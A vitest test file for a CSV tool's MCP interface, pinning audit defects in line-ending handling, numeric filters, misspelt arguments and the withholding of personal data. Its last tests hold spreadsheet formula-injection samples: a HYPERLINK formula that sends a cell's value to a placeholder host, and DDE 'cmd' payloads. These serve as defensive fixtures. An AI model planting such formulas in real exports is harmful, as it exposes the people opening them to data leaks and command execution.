// Defects found by the outside audit of 4 Dec 2026, each pinned so it can't
// come back: a fix that stopped part-way, eq ignoring the number parser,
// misspelt arguments dropped without a word, and personal values leaking
// through tools that promise counts.
import { afterAll, describe, expect, it } from "vitest";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { handleMessage } from "./mcp";
import { countFile } from "./count";
import { profileFile } from "./profile";

const dir = mkdtempSync(join(tmpdir(), "sift-audit-"));
afterAll(() => rmSync(dir, { recursive: true, force: true }));
const file = (name: string, text: string) => { const p = join(dir, name); writeFileSync(p, text); return p; };
let id = 1;
const call = (name: string, args: Record<string, unknown>) =>
  (handleMessage({ jsonrpc: "2.0", id: id++, method: "tools/call", params: { name, arguments: args } }) as any).result as {
    content: Array<{ text: string }>; structuredContent?: any; isError: boolean;
  };
const rules = file("rules.json", JSON.stringify({ guardrails: { stop_if_share_of_rows_changed_over: 1 } }));

describe("a fix never stops part-way", () => {
  it("refuses a file whose line endings change inside it, and changes nothing", () => {
    const text = 'id,name,note\r\n1, a ,x\r\n2,b,"q"\n3, c ,y\r\n4, d ,z\r\n5, e ,z\r\n6, f ,z\r\n';
    const p = file("mixed.csv", text);
    expect(profileFile(p).rows).toBe(6);
    const dry = call("sift_fix_dry_run", { file: p, fix: "trim", column: "name", rules });
    expect(dry.isError).toBe(true);
    expect(dry.content[0].text).toMatch(/disagree.*Nothing was changed/s);
    expect(readFileSync(p, "utf8")).toBe(text);
  });
  it("still fixes a file with one line ending throughout", () => {
    const p = file("plain.csv", "id,name\r\n1, a \r\n2,b\r\n");
    const dry = call("sift_fix_dry_run", { file: p, fix: "trim", column: "name", rules });
    expect(dry.isError).toBe(false);
    expect(dry.structuredContent.rowsIn).toBe(2);
  });
});

describe("eq and in read numbers the way gt and sum do", () => {
  const p = file("money.csv", 'id,v\n1,£12\n2," 7 "\n3,"1,234.50"\n4,$1.50\n5,10\n6,10.0\n7,£0.00\n8,abc\n');
  it("counts £12 as 12 and 1,234.50 as 1234.5", () => {
    expect(countFile(p, {}, { where: { field: "v", op: "eq", value: 12 } }).where!.count).toBe(1);
    expect(countFile(p, {}, { where: { field: "v", op: "eq", value: 1234.5 } }).where!.count).toBe(1);
    expect(countFile(p, {}, { where: { field: "v", op: "eq", value: 0 } }).where!.count).toBe(1);
    expect(countFile(p, {}, { where: { field: "v", op: "in", value: [10, 7] } }).where!.count).toBe(3);
  });
  it("the DuckDB engine gives the same counts", async () => {
    const { duckCount } = await import("./duck");
    const r = await duckCount({ type: "file", path: p }, {}, { where: { field: "v", op: "eq", value: 1234.5 } });
    expect(r.where!.count).toBe(1);
    const q = await duckCount({ type: "file", path: p }, {}, { where: { field: "v", op: "in", value: [10, 7] } });
    expect(q.where!.count).toBe(3);
  });
  it("warns about values that are not numbers", () => {
    const r = countFile(p, {}, { where: { field: "v", op: "eq", value: 12 } });
    expect(r.where!.warnings.join(" ")).toMatch(/v: 1 value\(s\) are not numbers/);
  });
  it("text comparisons are unchanged", () => {
    expect(countFile(p, {}, { where: { field: "v", op: "eq", value: "£12" } }).where!.count).toBe(1);
    expect(countFile(p, {}, { where: { field: "v", op: "eq", value: "12" } }).where!.count).toBe(0);
  });
});

describe("a misspelt argument is refused, not dropped", () => {
  const p = file("small.csv", "id,stage\n1,Active\n2,Lost\n");
  it("at the top level, with a suggestion", () => {
    const r = call("sift_count", { file: p, whre: { field: "stage", op: "eq", value: "Active" } });
    expect(r.isError).toBe(true);
    expect(r.content[0].text).toMatch(/whre \(did you mean where\?\), which Sift doesn't know/);
  });
  it("inside a nested object", () => {
    const r = call("sift_match", { left: { file: p, key: "id" }, right: { file: p, key: "id" }, normalizeKeys: ["trim"] });
    expect(r.isError).toBe(true);
    expect(r.content[0].text).toMatch(/normalizeKeys \(did you mean normaliseKeys\?\)/);
    const c = call("sift_match", { left: { file: p, key: "id" }, right: { file: p, key: "id" }, checks: [{ name: "x", rows: "left", where: { matched: true }, summ: "left.id" }] });
    expect(c.isError).toBe(true);
    expect(c.content[0].text).toMatch(/checks\[0\] has summ \(did you mean sum\?\)/);
  });
  it("on profile", () => {
    expect(call("sift_profile", { file: p, topvalues: 3 }).content[0].text).toMatch(/did you mean topValues/);
  });
});

describe("tools that promise counts never return personal values", () => {
  const p = file("people.csv", "id,email,contact,addr1,stage\n1,a@x.com,b@y.com,1 High St,Active\n2,c@x.com,b@y.com,1 High St,Lost\n3,d@x.com,e@y.com,2 Low Rd,Active\n");
  it("count invalid: counts only for a personal field", () => {
    const r = countFile(p, {}, { invalid: [{ field: "email", allowed: [] }] });
    expect(r.invalid.email.invalid).toBe(3);
    expect(r.invalid.email.values).toEqual([]);
    expect(r.invalid.email.withheld).toMatch(/personal/);
  });
  it("count invalid: values that look like emails are withheld whatever the column is called", () => {
    const q = file("odd.csv", "id,stage\n1,a@x.com\n2,b@x.com\n");
    expect(countFile(q, {}, { invalid: [{ field: "stage", allowed: ["Active"] }] }).invalid.stage.values).toEqual([]);
  });
  it("count invalid: ordinary bad values are still listed", () => {
    expect(countFile(p, {}, { invalid: [{ field: "stage", allowed: ["Active"] }] }).invalid.stage.values).toEqual([{ value: "Lost", count: 1 }]);
  });
  it("profile top values: contact and addr1 are withheld", () => {
    const v = profileFile(p, {}, { topValues: 3, columns: ["contact", "addr1"] }).values!;
    expect(v.contact.withheld).toMatch(/personal/);
    expect(v.addr1.withheld).toMatch(/personal/);
  });
  it("sample refuses a personal key", async () => {
    const args = { seed: "s", groups: [{ name: "all", file: p, key: "email", size: 2 }], trace: [{ label: "crm", file: p, key: "id" }] };
    const r = (await handleMessage({ jsonrpc: "2.0", id: id++, method: "tools/call", params: { name: "sift_sample", arguments: args } }) as any).result;
    expect(r.isError).toBe(true);
    expect(r.content[0].text).toMatch(/personal/);
  });
});

describe("a fix never makes a cell a live spreadsheet formula", () => {
  const text = 'id,name\n1," =HYPERLINK(""http://example.invalid/?x=""&A1,""Click"")"\n2, ok \n3," +44 7911 123456"\n4," -cmd|x!A1"\n5,=1+1 \n';
  it("trim flags the cell and leaves it, and still trims the rest", () => {
    const p = file("formula.csv", text);
    const dry = call("sift_fix_dry_run", { file: p, fix: "trim", column: "name", rules });
    expect(dry.isError).toBe(false);
    // Rows 2, 3 and 5 change: row 5 was a formula already. Rows 1 and 4 are flagged.
    expect(dry.structuredContent.wouldChange).toBe(3);
    expect(dry.structuredContent.flagged).toBe(2);
    expect(JSON.stringify(dry.structuredContent)).toMatch(/start like a spreadsheet formula/);
  });
  it("blank_to and set_if can't write one either", () => {
    const p = file("blank.csv", "id,note\n1,\n2,x\n");
    const dry = call("sift_fix_dry_run", { file: p, fix: "blank_to", column: "note", params: { value: "=cmd|x!A1" }, rules });
    expect(dry.structuredContent.wouldChange).toBe(0);
    expect(dry.structuredContent.flagged).toBe(1);
  });
});
